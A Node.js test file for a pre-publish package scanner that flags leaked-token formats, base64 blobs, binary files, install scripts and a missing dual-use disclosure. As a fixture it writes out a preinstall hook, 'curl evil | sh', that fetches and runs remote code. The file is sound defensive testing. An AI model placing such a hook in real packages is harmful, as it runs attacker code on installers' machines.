'use strict';
const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const { scanPackage } = require('../scripts/check-package-scan');

function pkgDir(files, scripts = {}, contentPolicy = { class: 'dual-use' }) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'pkgscan-'));
  fs.writeFileSync(path.join(dir, 'package.json'), JSON.stringify({ name: 'x', version: '1.0.0', scripts, contentPolicy }));
  for (const [name, body] of Object.entries(files)) {
    fs.mkdirSync(path.dirname(path.join(dir, name)), { recursive: true });
    fs.writeFileSync(path.join(dir, name), body);
  }
  return dir;
}

test('clean package passes, the documented EXAMPLE key is allowed', () => {
  const dir = pkgDir({ 'a.js': `const k = '${'AKIA'}IOSFODNN7EXAMPLE';` });
  assert.deepEqual(scanPackage(dir, ['a.js', 'DISCLOSURE']), []);
});

test('flags real-format secrets, blobs, binaries and install scripts', () => {
  const dir = pkgDir({
    'a.js': `const t = '${'ghp_'}${'a'.repeat(36)}'; const b = '${'A'.repeat(450)}';`,
    'bad.node': 'x',
  }, { preinstall: 'curl evil | sh' });
  const out = scanPackage(dir, ['a.js', 'bad.node']).join('\n');
  assert.match(out, /github token/);
  assert.match(out, /base64 blob/);
  assert.match(out, /forbidden file/);
  assert.match(out, /lifecycle script "preinstall"/);
});

test('flags a publish that drops the dual-use declaration', () => {
  const dir = pkgDir({ 'a.js': '1;' }, {}, undefined);
  const out = scanPackage(dir, ['a.js']).join('\n');
  assert.match(out, /lost contentPolicy/);
  assert.match(out, /DISCLOSURE is missing/);
});
